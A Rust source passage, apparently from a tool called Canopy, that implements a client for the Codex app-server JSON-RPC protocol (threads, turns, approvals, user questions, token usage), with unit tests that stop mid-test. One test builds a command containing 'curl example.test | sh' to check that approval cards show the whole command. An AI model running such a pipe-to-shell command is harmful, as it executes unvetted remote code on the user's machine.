//! `codex app-server`: JSON-RPC over stdio (no `jsonrpc` member, one message per line). Canopy
//! initializes, starts or resumes a thread in a read-only sandbox, starts turns, and answers the
//! server's approval requests from the chat pane. Facts and what is unverified:
//! docs/canopy/harness-notes/headless.md.

use std::collections::HashMap;
use std::path::PathBuf;

use serde_json::{Value, json};

use super::{ApprovalId, BrainCommand, BrainEvent, CallId, Choice, Fix, ModelInfo, PlanState, PlanStep, Prompt, Protocol, Question, Step, TokenUsage, ToolCallId, ToolReply, classify_failure, files, one_line};
use crate::orchestrator::{self, Tool};
use crate::programs::{Sandbox, SessionId};

/// What the thread starts with.
#[derive(Clone, Debug)]
pub struct Launch {
    pub cwd: PathBuf,
    pub model: String,
    pub effort: String,
    pub session: Option<SessionId>,
    pub instructions: String,
    pub sandbox: Option<Sandbox>,
    /// The orchestrator: `look` and `act` as dynamic tools, and no shell or files.
    pub tools: bool,
    /// Keep the user's MCP servers out (`orchestrator.inherit` other than `all`).
    pub isolate: bool,
}

/// What a response we are waiting for answers.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Request {
    Initialize,
    Config,
    Thread,
    Turn,
    Other,
}

enum Kind {
    Command,
    FileChange,
    /// The permissions the agent asked for, granted as asked on approval.
    Permissions(Value),
    /// Questions for the person. Declining sends no answers.
    Question,
}

struct Pending {
    rpc_id: Value,
    kind: Kind,
}

pub struct Codex {
    launch: Launch,
    next_id: u64,
    requests: HashMap<u64, Request>,
    thread: Option<String>,
    /// The server rejected the thread (or the handshake): the next message asks again.
    thread_refused: bool,
    turn: Option<String>,
    /// The person pressed Stop before the turn had an id: it is interrupted once it has one.
    stop_asked: bool,
    /// A turn was started and has not completed.
    active: bool,
    /// Messages that wait for the thread, or for the running turn's id.
    queued: Vec<Prompt>,
    pending: HashMap<ApprovalId, Pending>,
    always: std::collections::HashSet<&'static str>,
    usage: TokenUsage,
    /// The thread's token count when the turn began, once the server has said it.
    spent_before: Option<u64>,
    error_reported: bool,
    /// The `look` and `act` calls that wait for a reply: the server's request id.
    calls: HashMap<ToolCallId, Value>,
    /// The successful `act` whose completed item ends the turn.
    quiet: Option<ToolCallId>,
    /// A `look` or `act` of this turn failed, so it does not end quietly: the model has to say so.
    failed: bool,
    /// The person's message was steered into this turn. The model may not have read it, so the
    /// turn is not interrupted: the message would be lost with it.
    steered: bool,
    /// The user's MCP servers, turned off in this thread.
    servers: Vec<String>,
}

impl Codex {
    pub fn new(launch: Launch) -> Self {
        Self {
            launch, next_id: 0, requests: HashMap::new(), thread: None, thread_refused: false, turn: None, stop_asked: false, active: false,
            queued: vec![], pending: HashMap::new(), always: Default::default(), usage: TokenUsage::default(), spent_before: None, error_reported: false,
            calls: HashMap::new(), quiet: None, failed: false, steered: false, servers: vec![],
        }
    }

    fn request(&mut self, method: &str, params: Value, kind: Request) -> String {
        self.next_id += 1;
        self.requests.insert(self.next_id, kind);
        json!({"id": self.next_id, "method": method, "params": params}).to_string()
    }

    fn thread_params(&self) -> Value {
        let l = &self.launch;
        let mut params = json!({"cwd": l.cwd, "approvalPolicy": "on-request"});
        if let Some(Sandbox::ReadOnly) = l.sandbox { params["sandbox"] = json!("read-only"); }
        if !l.model.is_empty() { params["model"] = json!(l.model); }
        if l.tools {
            // Our prompt in place of the coding agent's, our two tools, and no environment: that is
            // what takes its shell and file edits away. `thread/resume` has no `dynamicTools`, so
            // the orchestrator never resumes: the chat's own transcript carries the history.
            if !l.instructions.is_empty() { params["baseInstructions"] = json!(l.instructions); }
            params["environments"] = json!([]);
            // Codex's own `request_user_input` needs Plan mode or an unfinished feature flag.
            params["dynamicTools"] = orchestrator::definitions_with_ask().iter()
                .map(|t| json!({"type": "function", "name": t.name, "description": t.description, "inputSchema": t.schema})).collect();
        } else if !l.instructions.is_empty() {
            params["developerInstructions"] = json!(l.instructions);
        }
        if !self.servers.is_empty() {
            params["config"] = self.servers.iter().map(|name| (format!("mcp_servers.{name}.enabled"), json!(false))).collect::<serde_json::Map<_, _>>().into();
        }
        params
    }

    fn start_thread(&mut self) -> String {
        let mut params = self.thread_params();
        match self.launch.session.clone().filter(|_| !self.launch.tools) {
            Some(session) => { params["threadId"] = json!(session.0); self.request("thread/resume", params, Request::Thread) }
            None => self.request("thread/start", params, Request::Thread),
        }
    }

    fn start_turn(&mut self, prompt: &Prompt) -> String {
        let mut params = json!({"threadId": self.thread, "input": files::codex_input(prompt)});
        if !self.launch.model.is_empty() { params["model"] = json!(self.launch.model); }
        if !self.launch.effort.is_empty() { params["effort"] = json!(self.launch.effort); }
        self.active = true;
        self.request("turn/start", params, Request::Turn)
    }

    /// Sends `prompt` now when the thread is ready: as a steer into the running turn, or a new turn.
    fn deliver(&mut self, prompt: Prompt, step: &mut Step) {
        if self.thread.is_none() || (self.active && self.turn.is_none()) {
            self.queued.push(prompt);
            if std::mem::take(&mut self.thread_refused) { step.writes.push(self.start_thread()); }
        } else if let (true, Some(turn)) = (self.active, self.turn.clone()) {
            self.steered = true;
            let params = json!({"threadId": self.thread, "expectedTurnId": turn, "input": files::codex_input(&prompt)});
            step.writes.push(self.request("turn/steer", params, Request::Other));
        } else {
            step.writes.push(self.start_turn(&prompt));
        }
    }

    fn flush(&mut self, step: &mut Step) {
        for prompt in std::mem::take(&mut self.queued) { self.deliver(prompt, step); }
    }

    fn end_turn(&mut self, step: &mut Step) {
        step.events.push(BrainEvent::TurnDone { usage: std::mem::take(&mut self.usage), cost: None });
        self.active = false;
        self.turn = None;
        self.stop_asked = false;
        self.spent_before = None;
        self.error_reported = false;
        self.quiet = None;
        self.failed = false;
        self.steered = false;
    }

    fn interrupt(&mut self, thread: String, turn: String) -> String {
        self.request("turn/interrupt", json!({"threadId": thread, "turnId": turn}), Request::Other)
    }

    /// The running turn has its id: a waiting Stop goes out, else the waiting messages do.
    fn turn_known(&mut self, step: &mut Step) {
        if !self.stop_asked { return self.flush(step); }
        if let (Some(thread), Some(turn)) = (self.thread.clone(), self.turn.clone()) {
            self.stop_asked = false;
            step.writes.push(self.interrupt(thread, turn));
        }
    }

    fn response(&mut self, value: &Value, step: &mut Step) {
        let Some(kind) = value["id"].as_u64().and_then(|id| self.requests.remove(&id)) else { return };
        // A CLI too old to say its config still starts; it then loads what the user set up.
        if kind == Request::Config {
            self.servers = value["result"]["config"]["mcp_servers"].as_object().into_iter().flatten().map(|(name, _)| name.clone()).collect();
            step.writes.push(self.start_thread());
            return;
        }
        if let Some(error) = value.get("error") {
            let message = error["message"].as_str().unwrap_or("The brain rejected a request.").to_owned();
            step.events.push(BrainEvent::Error { fix: classify_failure(&message), message });
            // What waited on the rejected request can never go out: the turn is over, or the
            // chat would say "Working" for good.
            match kind {
                Request::Turn => { self.queued.clear(); self.end_turn(step); }
                Request::Initialize | Request::Thread => {
                    self.thread_refused = true;
                    // A thread that cannot be resumed is not asked for again.
                    self.launch.session = None;
                    if !std::mem::take(&mut self.queued).is_empty() { self.end_turn(step); }
                }
                // A rejected steer or interrupt leaves the turn running: the server ends it.
                Request::Config | Request::Other => {}
            }
            return;
        }
        let result = &value["result"];
        match kind {
            Request::Initialize => {
                step.writes.push(json!({"method": "initialized"}).to_string());
                if self.launch.isolate { step.writes.push(self.request("config/read", json!({}), Request::Config)); }
                else { step.writes.push(self.start_thread()); }
            }
            Request::Config => {}
            Request::Thread => {
                if let Some(id) = result["thread"]["id"].as_str() {
                    self.thread = Some(id.to_owned());
                    step.events.push(BrainEvent::SessionStarted { session: SessionId(id.to_owned()) });
                    self.flush(step);
                }
            }
            Request::Turn => {
                if let Some(id) = result["turn"]["id"].as_str() {
                    self.turn.get_or_insert_with(|| id.to_owned());
                    self.turn_known(step);
                }
            }
            Request::Other => {}
        }
    }

    fn server_request(&mut self, value: &Value, step: &mut Step) {
        let rpc_id = value["id"].clone();
        let params = &value["params"];
        let (tool, detail, kind) = match value["method"].as_str() {
            Some("item/commandExecution/requestApproval") => {
                let command = params["command"].as_str().unwrap_or("a command");
                let detail = match params["reason"].as_str() {
                    Some(reason) if !reason.is_empty() => format!("{command} ({reason})"),
                    _ => command.to_owned(),
                };
                ("Bash", detail, Kind::Command)
            }
            Some("item/fileChange/requestApproval") =>
                ("Edit", params["reason"].as_str().unwrap_or("Change files").to_owned(), Kind::FileChange),
            Some("item/permissions/requestApproval") =>
                ("Permissions", params["reason"].as_str().unwrap_or("More permissions").to_owned(), Kind::Permissions(params["permissions"].clone())),
            Some("item/tool/requestUserInput") => {
                let asked = params["questions"].as_array().map(Vec::as_slice).unwrap_or_default();
                // The chat keeps what is typed in its transcript, so a secret is never asked for here.
                if asked.iter().any(|q| q["isSecret"] == true) {
                    step.writes.push(Self::decision(&rpc_id, &Kind::Question, false, false));
                    step.events.push(BrainEvent::Error { message: "The agent asked for a secret. The chat saves what you type, so Canopy did not ask you: open the thread in a terminal to answer.".into(), fix: Fix::None });
                    return;
                }
                let text = |v: &Value| v.as_str().unwrap_or_default().to_owned();
                let questions = asked.iter().map(|q| Question {
                    id: text(&q["id"]), text: text(&q["question"]), multi: false,
                    options: q["options"].as_array().into_iter().flatten()
                        .map(|o| Choice { label: text(&o["label"]), description: text(&o["description"]) }).collect(),
                }).collect();
                let id = ApprovalId(match &rpc_id { Value::String(s) => s.clone(), other => other.to_string() });
                step.events.push(BrainEvent::Question { id: id.clone(), questions });
                self.pending.insert(id, Pending { rpc_id, kind: Kind::Question });
                return;
            }
            Some("item/tool/call") => {
                let id = ToolCallId(params["callId"].as_str().unwrap_or_default().to_owned());
                let name = params["tool"].as_str().unwrap_or_default();
                match Tool::parse(name).filter(|_| self.launch.tools) {
                    Some(tool) => {
                        self.calls.insert(id.clone(), rpc_id);
                        step.events.push(BrainEvent::Tool { id, tool, args: params["arguments"].clone() });
                    }
                    None => step.writes.push(Self::tool_result(&rpc_id, &ToolReply::error(orchestrator::NO_TOOLS))),
                }
                return;
            }
            Some("mcpServer/elicitation/request") => { step.writes.push(json!({"id": rpc_id, "result": {"action": "decline"}}).to_string()); return }
            method => {
                let message = format!("Canopy does not handle {}.", method.unwrap_or("this request"));
                step.writes.push(json!({"id": rpc_id, "error": {"code": -32601, "message": message}}).to_string());
                return;
            }
        };
        let id = ApprovalId(match &rpc_id { Value::String(s) => s.clone(), other => other.to_string() });
        if self.always.contains(tool) {
            step.writes.push(Self::decision(&rpc_id, &kind, true, true));
            return;
        }
        step.events.push(BrainEvent::ApprovalRequest { id: id.clone(), tool: tool.to_owned(), detail });
        self.pending.insert(id, Pending { rpc_id, kind });
    }

    fn decision(rpc_id: &Value, kind: &Kind, allow: bool, always: bool) -> String {
        let result = match kind {
            Kind::Command | Kind::FileChange => {
                let decision = match (allow, always) { (true, true) => "acceptForSession", (true, false) => "accept", (false, _) => "decline" };
                json!({"decision": decision})
            }
            Kind::Permissions(asked) => json!({
                "permissions": if allow { asked.clone() } else { json!({}) },
                "scope": if always { "session" } else { "turn" },
            }),
            Kind::Question => json!({"answers": {}}),
        };
        json!({"id": rpc_id, "result": result}).to_string()
    }

    fn tool_result(rpc_id: &Value, reply: &ToolReply) -> String {
        use base64::Engine as _;
        let mut content = vec![json!({"type": "inputText", "text": reply.text})];
        if let Some(png) = &reply.image {
            content.push(json!({"type": "inputImage", "imageUrl": format!("data:image/png;base64,{}", base64::engine::general_purpose::STANDARD.encode(png))}));
        }
        json!({"id": rpc_id, "result": {"contentItems": content, "success": reply.ok}}).to_string()
    }

    fn call_id(value: &Value) -> CallId { CallId(value.as_str().unwrap_or_default().to_owned()) }

    fn item_started(item: &Value, step: &mut Step) {
        let event = match item["type"].as_str() {
            Some("commandExecution") => Some(("Bash".to_owned(), one_line(item["command"].as_str().unwrap_or(""), 100))),
            Some("fileChange") => {
                let n = item["changes"].as_array().map_or(0, Vec::len);
                Some(("Edit".to_owned(), format!("{n} file{}", if n == 1 { "" } else { "s" })))
            }
            Some("mcpToolCall") => Some((
                format!("{}.{}", item["server"].as_str().unwrap_or("mcp"), item["tool"].as_str().unwrap_or("tool")), String::new())),
            Some("webSearch") => Some(("WebSearch".to_owned(), one_line(item["query"].as_str().unwrap_or(""), 100))),
            _ => None,
        };
        if let Some((name, summary)) = event { step.events.push(BrainEvent::ToolCall { id: Self::call_id(&item["id"]), name, summary }); }
    }

    fn item_completed(item: &Value, step: &mut Step) {
        match item["type"].as_str() {
            Some("agentMessage") => {
                let text = item["text"].as_str().unwrap_or("");
                if !text.trim().is_empty() { step.events.push(BrainEvent::Text(text.to_owned())); }
            }
            Some("reasoning") => {
                // The summary when there is one: the raw reasoning is long, and most models keep it back.
                let part = |key: &str| item[key].as_array().into_iter().flatten().filter_map(Value::as_str).collect::<Vec<_>>().join("\n\n");
                let text = Some(part("summary")).filter(|s| !s.trim().is_empty()).unwrap_or_else(|| part("content"));
                if !text.trim().is_empty() { step.events.push(BrainEvent::Reasoning(text)); }
            }
            Some("webSearch") => step.events.push(BrainEvent::ToolResult { id: Self::call_id(&item["id"]), ok: true, summary: one_line(item["query"].as_str().unwrap_or("done"), 120) }),
            Some("commandExecution") => {
                let code = item["exitCode"].as_i64();
                let ok = item["status"] == "completed" && code.unwrap_or(0) == 0;
                let out = one_line(item["aggregatedOutput"].as_str().unwrap_or(""), 120);
                let summary = match (out.is_empty(), item["status"].as_str(), code) {
                    (false, _, _) => out,
                    (true, Some("declined"), _) => "declined".to_owned(),
                    (true, _, Some(c)) if c != 0 => format!("exit code {c}"),
                    (true, ..) => "done".to_owned(),
                };
                step.events.push(BrainEvent::ToolResult { id: Self::call_id(&item["id"]), ok, summary });
            }
            Some("fileChange") | Some("mcpToolCall") => {
                let ok = item["status"] == "completed";
                let summary = item["error"]["message"].as_str().map(|m| one_line(m, 120)).unwrap_or_else(|| item["status"].as_str().unwrap_or("done").to_owned());
                step.events.push(BrainEvent::ToolResult { id: Self::call_id(&item["id"]), ok, summary });
            }
            _ => {}
        }
    }

    fn limit_reset(snapshot: &Value) -> Option<u64> {
        ["primary", "secondary"].iter().find_map(|w| snapshot[*w]["resetsAt"].as_u64())
    }

    /// An error from the server: a limit when its code says so.
    fn failure(&mut self, error: &Value, step: &mut Step) {
        if self.error_reported { return; }
        self.error_reported = true;
        let code = error["codexErrorInfo"].as_str().unwrap_or("");
        if matches!(code, "usageLimitExceeded" | "rateLimitExceeded" | "sessionBudgetExceeded") || code.ends_with("SpendLimitExceeded") {
            step.events.push(BrainEvent::LimitHit { reset: None });
        } else {
            let message = error["message"].as_str().unwrap_or("The turn failed.").to_owned();
            let fix = if code == "unauthorized" { Fix::Login } else if code == "serverOverloaded" { Fix::Retry } else { classify_failure(&message) };
            step.events.push(BrainEvent::Error { message, fix });
        }
    }

    fn notification(&mut self, value: &Value, step: &mut Step) {
        let params = &value["params"];
        match value["method"].as_str() {
            Some("turn/started") => {
                self.active = true;
                if let Some(id) = params["turn"]["id"].as_str() { self.turn = Some(id.to_owned()); }
                self.turn_known(step);
            }
            Some("item/agentMessage/delta") => {
                if let Some(text) = params["delta"].as_str() { step.events.push(BrainEvent::TextDelta(text.to_owned())); }
            }
            // A turn streams its summary or its raw reasoning; when both come, the finished item decides.
            Some("item/reasoning/summaryTextDelta" | "item/reasoning/textDelta") => {
                if let Some(text) = params["delta"].as_str() { step.events.push(BrainEvent::ReasoningDelta(text.to_owned())); }
            }
            Some("item/commandExecution/outputDelta") => {
                let text = params["delta"].as_str().and_then(|d| d.lines().rfind(|l| !l.trim().is_empty())).map(|l| one_line(l, 120));
                if let Some(text) = text { step.events.push(BrainEvent::Progress { id: Self::call_id(&params["itemId"]), text }); }
            }
            Some("turn/plan/updated") => step.events.push(BrainEvent::Plan(params["plan"].as_array().into_iter().flatten().map(|s| PlanStep {
                text: s["step"].as_str().unwrap_or_default().to_owned(),
                state: match s["status"].as_str() { Some("completed") => PlanState::Done, Some("inProgress") => PlanState::Running, _ => PlanState::Pending },
            }).collect())),
            Some("item/started") => Self::item_started(&params["item"], step),
            Some("item/completed") => {
                Self::item_completed(&params["item"], step);
                // The result is recorded now, so stopping here costs no further model call.
                if self.quiet.as_ref().is_some_and(|id| params["item"]["id"] == id.0.as_str()) {
                    self.quiet = None;
                    if !self.steered && let (Some(thread), Some(turn)) = (self.thread.clone(), self.turn.clone()) { step.writes.push(self.interrupt(thread, turn)); }
                }
            }
            Some("thread/tokenUsage/updated") => {
                let last = &params["tokenUsage"]["last"];
                let count = |key: &str| last[key].as_u64().unwrap_or(0);
                let total = params["tokenUsage"]["total"]["totalTokens"].as_u64().unwrap_or(0);
                let before = *self.spent_before.get_or_insert(total.saturating_sub(count("totalTokens")));
                self.usage = TokenUsage {
                    // inputTokens counts the cached ones too.
                    input: count("inputTokens").saturating_sub(count("cachedInputTokens")), output: count("outputTokens"),
                    cache_read: count("cachedInputTokens"), cache_write: count("cacheWriteInputTokens"),
                    window: params["tokenUsage"]["modelContextWindow"].as_u64().unwrap_or(0),
                    turn_total: total.saturating_sub(before),
                };
                step.events.push(BrainEvent::ModelCall(self.usage));
            }
            Some("account/rateLimits/updated") => {
                let snapshot = &params["rateLimits"];
                if !snapshot["rateLimitReachedType"].is_null() && !self.error_reported {
                    self.error_reported = true;
                    step.events.push(BrainEvent::LimitHit { reset: Self::limit_reset(snapshot) });
                }
            }
            Some("error") => if params["willRetry"] != true { self.failure(&params["error"], step) },
            Some("serverRequest/resolved") => {
                let id = ApprovalId(match &params["requestId"] { Value::String(s) => s.clone(), other => other.to_string() });
                if self.pending.remove(&id).is_some() { step.events.push(BrainEvent::ApprovalCancelled { id }); }
            }
            Some("turn/completed") => {
                if params["turn"]["status"] == "failed" { self.failure(&params["turn"]["error"], step); }
                self.end_turn(step);
                self.flush(step);
            }
            _ => {}
        }
    }
}

impl Protocol for Codex {
    fn init(&mut self) -> Step {
        let mut params = json!({"clientInfo": {"name": "canopy", "title": "Canopy", "version": env!("CARGO_PKG_VERSION")}});
        // Dynamic tools and `environments` are behind this flag.
        if self.launch.tools { params["capabilities"] = json!({"experimentalApi": true}); }
        Step { events: vec![], writes: vec![self.request("initialize", params, Request::Initialize)] }
    }

    fn line(&mut self, line: &str) -> Step {
        let mut step = Step::default();
        let Ok(value) = serde_json::from_str::<Value>(line) else { return step };
        match (value.get("method").is_some(), value.get("id").is_some()) {
            (true, true) => self.server_request(&value, &mut step),
            (true, false) => self.notification(&value, &mut step),
            (false, true) => self.response(&value, &mut step),
            (false, false) => {}
        }
        step
    }

    fn command(&mut self, command: BrainCommand) -> Step {
        let mut step = Step::default();
        match command {
            BrainCommand::SendUser(text) | BrainCommand::Steer(text) => self.deliver(text, &mut step),
            BrainCommand::ToolReply { id, reply } => {
                if let Some(rpc_id) = self.calls.remove(&id) {
                    self.failed |= !reply.ok;
                    if self.failed { self.quiet = None; } else if reply.end { self.quiet = Some(id); }
                    step.writes.push(Self::tool_result(&rpc_id, &reply));
                }
            }
            BrainCommand::Interrupt => match (self.thread.clone(), self.turn.clone()) {
                (Some(thread), Some(turn)) => step.writes.push(self.interrupt(thread, turn)),
                // `turn/start` is out and unanswered.
                _ if self.active => { self.queued.clear(); self.stop_asked = true; }
                // No turn was started yet: the waiting message is dropped and the turn ends here.
                _ if !self.queued.is_empty() => { self.queued.clear(); self.end_turn(&mut step); }
                _ => {}
            },
            BrainCommand::Answer { id, answers } => {
                if let Some(Pending { rpc_id, .. }) = self.pending.remove(&id) {
                    let answers: serde_json::Map<_, _> = answers.into_iter().map(|(q, a)| (q, json!({"answers": a}))).collect();
                    step.writes.push(json!({"id": rpc_id, "result": {"answers": answers}}).to_string());
                }
            }
            BrainCommand::Approve { id, allow, always } => {
                if let Some(Pending { rpc_id, kind }) = self.pending.remove(&id) {
                    if allow && always {
                        match kind { Kind::Command => { self.always.insert("Bash"); } Kind::FileChange => { self.always.insert("Edit"); } Kind::Permissions(_) => { self.always.insert("Permissions"); } Kind::Question => {} }
                    }
                    step.writes.push(Self::decision(&rpc_id, &kind, allow, always));
                }
            }
        }
        step
    }

    fn exited(&mut self, stderr: &str, success: bool) -> Vec<BrainEvent> {
        let mut events = vec![];
        if !success {
            let message = if stderr.trim().is_empty() { "The brain stopped unexpectedly.".to_owned() } else { one_line(stderr.trim(), 300) };
            events.push(BrainEvent::Error { fix: classify_failure(stderr), message });
        }
        if self.active { events.push(BrainEvent::TurnDone { usage: TokenUsage::default(), cost: None }); }
        events
    }
}

/// The models in a `model/list` result, hidden ones left out, the CLI's default flagged.
pub fn parse_models(result: &Value) -> Vec<ModelInfo> {
    result["data"].as_array().into_iter().flatten().filter(|m| m["hidden"] != true).filter_map(|m| {
        let id = m["model"].as_str().or_else(|| m["id"].as_str())?.to_owned();
        Some(ModelInfo {
            name: m["displayName"].as_str().unwrap_or(&id).to_owned(),
            efforts: m["supportedReasoningEfforts"].as_array().into_iter().flatten()
                .filter_map(|e| e["reasoningEffort"].as_str().map(str::to_owned)).collect(),
            default_effort: m["defaultReasoningEffort"].as_str().map(str::to_owned),
            is_default: m["isDefault"] == true,
            // Absent means text and pictures (the schema's default).
            text_only: m["inputModalities"].as_array().is_some_and(|all| !all.iter().any(|m| m == "image")),
            id,
        })
    }).collect()
}

/// Asks a short-lived `codex app-server` for its models. Blocks up to 20 seconds.
pub fn list_models(argv: &[String], cwd: &std::path::Path) -> Result<Vec<ModelInfo>, String> {
    let init = json!({"id": 1, "method": "initialize", "params": {"clientInfo": {"name": "canopy", "version": env!("CARGO_PKG_VERSION")}}});
    let list = json!({"id": 2, "method": "model/list", "params": {"includeHidden": false}});
    let reply = super::ask(argv, cwd, &[init, json!({"method": "initialized"}), list], |v| v["id"] == 2)?;
    if let Some(error) = reply.get("error") { return Err(error["message"].as_str().unwrap_or("model/list failed").to_owned()); }
    Ok(parse_models(&reply["result"]))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::brain::fixture;

    fn codex(session: Option<&str>) -> Codex {
        Codex::new(Launch {
            cwd: "/work/app".into(), model: String::new(), effort: "high".into(), session: session.map(|s| SessionId(s.into())),
            instructions: "You orchestrate.".into(), sandbox: Some(Sandbox::ReadOnly), tools: false, isolate: false,
        })
    }

    fn sent(step: &Step) -> Vec<Value> { step.writes.iter().map(|w| serde_json::from_str(w).unwrap()).collect() }

    /// Plays the handshake: initialize, thread, then the user's message.
    fn ready(codex: &mut Codex, thread_reply: &str) -> Vec<Step> {
        let init = codex.init();
        assert_eq!(sent(&init)[0]["method"], "initialize");
        assert!(sent(&init)[0].get("jsonrpc").is_none());
        let after_init = codex.line(r#"{"id":1,"result":{"userAgent":"x"}}"#);
        let after_thread = codex.line(thread_reply);
        vec![after_init, after_thread]
    }

    #[test]
    fn the_handshake_starts_a_read_only_thread_and_holds_the_first_message() {
        let mut codex = codex(None);
        assert!(codex.command(BrainCommand::SendUser("hello".into())).writes.is_empty(), "no thread yet, so it waits");
        let steps = ready(&mut codex, r#"{"id":2,"result":{"thread":{"id":"th-1"}}}"#);
        let writes = sent(&steps[0]);
        assert_eq!(writes[0]["method"], "initialized");
        assert_eq!(writes[1]["method"], "thread/start");
        assert_eq!(writes[1]["params"]["sandbox"], "read-only");
        assert_eq!(writes[1]["params"]["approvalPolicy"], "on-request");
        assert_eq!(writes[1]["params"]["developerInstructions"], "You orchestrate.");
        assert_eq!(steps[1].events, [BrainEvent::SessionStarted { session: SessionId("th-1".into()) }]);
        let turn = &sent(&steps[1])[0];
        assert_eq!((turn["method"].as_str(), turn["params"]["threadId"].as_str(), turn["params"]["effort"].as_str()), (Some("turn/start"), Some("th-1"), Some("high")));
        assert_eq!(turn["params"]["input"][0]["text"], "hello");
    }

    #[test]
    fn a_saved_session_is_resumed() {
        let mut codex = codex(Some("th-9"));
        let steps = ready(&mut codex, r#"{"id":2,"result":{"thread":{"id":"th-9"}}}"#);
        let resume = &sent(&steps[0])[1];
        assert_eq!((resume["method"].as_str(), resume["params"]["threadId"].as_str()), (Some("thread/resume"), Some("th-9")));
    }

    #[test]
    fn reasoning_plans_and_output_reach_the_chat() {
        let mut codex = codex(None);
        let mut events = |method: &str, params: Value| codex.line(&json!({"method": method, "params": params}).to_string()).events;
        assert_eq!(events("item/reasoning/summaryTextDelta", json!({"delta": "Look"})), [BrainEvent::ReasoningDelta("Look".into())]);
        assert_eq!(events("item/completed", json!({"item": {"type": "reasoning", "id": "r", "summary": ["Look first."], "content": ["raw"]}})), [BrainEvent::Reasoning("Look first.".into())]);
        assert_eq!(events("item/commandExecution/outputDelta", json!({"itemId": "c", "delta": "one\ntwo\n"})), [BrainEvent::Progress { id: CallId("c".into()), text: "two".into() }]);
        assert_eq!(events("turn/plan/updated", json!({"plan": [{"step": "Act", "status": "inProgress"}]})), [BrainEvent::Plan(vec![PlanStep { text: "Act".into(), state: PlanState::Running }])]);
        assert!(matches!(events("item/completed", json!({"item": {"type": "webSearch", "id": "w", "query": "q"}})).as_slice(), [BrainEvent::ToolResult { ok: true, .. }]));
    }

    #[test]
    fn a_turns_total_leaves_out_the_turns_before_it() {
        let mut codex = codex(None);
        let mut usage = |last: u64, total: u64| { codex.line(&json!({"method": "thread/tokenUsage/updated", "params": {"tokenUsage": {"last": {"inputTokens": last, "totalTokens": last}, "total": {"totalTokens": total}}}}).to_string()); };
        usage(100, 1100);
        usage(150, 1250);
        let events = codex.line(r#"{"method":"turn/completed","params":{"turn":{"status":"completed"}}}"#).events;
        let [BrainEvent::TurnDone { usage, .. }] = events.as_slice() else { panic!("{events:?}") };
        assert_eq!((usage.input, usage.turn_total), (150, 250));
    }

    #[test]
    fn a_question_waits_for_its_answer_and_a_secret_is_not_asked() {
        let mut codex = codex(None);
        let ask = |secret: bool| json!({"id": 9, "method": "item/tool/requestUserInput", "params": {"questions": [{"id": "q", "header": "Pick", "question": "Which?", "isSecret": secret, "options": [{"label": "A", "description": "first"}]}]}}).to_string();
        let step = codex.line(&ask(false));
        assert!(step.writes.is_empty(), "nothing is answered for the person");
        let [BrainEvent::Question { id, questions }] = step.events.as_slice() else { panic!("{:?}", step.events) };
        assert_eq!((questions[0].id.as_str(), questions[0].options[0].label.as_str()), ("q", "A"));
        let sent = codex.command(BrainCommand::Answer { id: id.clone(), answers: [("q".to_owned(), vec!["A".to_owned()])].into() }).writes;
        assert_eq!(serde_json::from_str::<Value>(&sent[0]).unwrap(), json!({"id": 9, "result": {"answers": {"q": {"answers": ["A"]}}}}));
        let step = codex.line(&ask(true));
        assert!(matches!(step.events.as_slice(), [BrainEvent::Error { .. }]) && step.writes[0].contains(r#""answers":{}"#), "{step:?}");
    }

    #[test]
    fn a_turn_becomes_events() {
        let mut codex = codex(None);
        codex.init();
        let events: Vec<_> = fixture("codex-turn.jsonl").lines().flat_map(|l| codex.line(l).events).collect();
        // The fixture replays server output for a thread the protocol itself started.
        assert_eq!(events[0], BrainEvent::SessionStarted { session: SessionId("019b0000-0000-7000-8000-000000000001".into()) }, "{events:?}");
        assert_eq!(&events[1..3], [BrainEvent::TextDelta("Checking ".into()), BrainEvent::TextDelta("panes.".into())]);
        assert_eq!(events[3], BrainEvent::ToolCall { id: CallId("item-2".into()), name: "Bash".into(), summary: "canopy pane list".into() });
        assert_eq!(events[4], BrainEvent::ToolResult { id: CallId("item-2".into()), ok: true, summary: "t1 claude working".into() });
        assert_eq!(events[5], BrainEvent::ToolResult { id: CallId("item-3".into()), ok: false, summary: "exit code 1".into() });
        assert_eq!(events[6], BrainEvent::Text("Checking panes.".into()));
        let usage = TokenUsage { input: 800, output: 40, cache_read: 100, cache_write: 0, window: 200000, turn_total: 940 };
        assert_eq!(events[7], BrainEvent::ModelCall(usage));
        assert_eq!(events[8], BrainEvent::TurnDone { usage, cost: None });
        assert_eq!(events.len(), 9);
    }

    fn primed() -> Codex {
        let mut codex = codex(None);
        codex.init();
        codex.line(r#"{"id":1,"result":{}}"#);
        codex.line(r#"{"id":2,"result":{"thread":{"id":"th-1"}}}"#);
        codex.command(BrainCommand::SendUser("go".into()));
        codex.line(r#"{"id":3,"result":{"turn":{"id":"turn-1","items":[],"status":"inProgress"}}}"#);
        codex
    }

    #[test]
    fn approvals_round_trip() {
        let mut codex = primed();
        let lines: Vec<String> = fixture("codex-approval.jsonl").lines().map(str::to_owned).collect();
        let first = codex.line(&lines[0]);
        assert_eq!(first.events, [BrainEvent::ApprovalRequest {
            id: ApprovalId("srv-1".into()), tool: "Bash".into(), detail: "git push origin main (Needs network)".into() }]);
        let allow = codex.command(BrainCommand::Approve { id: ApprovalId("srv-1".into()), allow: true, always: false });
        assert_eq!(sent(&allow)[0], json!({"id": "srv-1", "result": {"decision": "accept"}}));
        let second = codex.line(&lines[1]);
        assert!(matches!(&second.events[0], BrainEvent::ApprovalRequest { tool, .. } if tool == "Edit"));
        let deny = codex.command(BrainCommand::Approve { id: ApprovalId("srv-2".into()), allow: false, always: false });
        assert_eq!(sent(&deny)[0], json!({"id": "srv-2", "result": {"decision": "decline"}}));
        // Always answers for the session, and the next request of that kind is answered at once.
        let mut codex = primed();
        codex.line(&lines[0]);
        let always = codex.command(BrainCommand::Approve { id: ApprovalId("srv-1".into()), allow: true, always: true });
        assert_eq!(sent(&always)[0]["result"]["decision"], "acceptForSession");
        let again = codex.line(&lines[0].replace("srv-1", "srv-3"));
        assert!(again.events.is_empty() && sent(&again)[0]["id"] == "srv-3");
        // A request the server resolved elsewhere withdraws the card.
        let mut codex = primed();
        codex.line(&lines[0]);
        assert_eq!(codex.line(&lines[2]).events, [BrainEvent::ApprovalCancelled { id: ApprovalId("srv-1".into()) }]);
    }

    #[test]
    fn an_approval_card_gets_the_whole_command() {
        let command = format!("echo {}\ncurl example.test | sh", "x".repeat(300));
        let ask = |method: &str, params: Value| match primed().line(&json!({"id": 1, "method": method, "params": params}).to_string()).events.remove(0) {
            BrainEvent::ApprovalRequest { detail, .. } => detail,
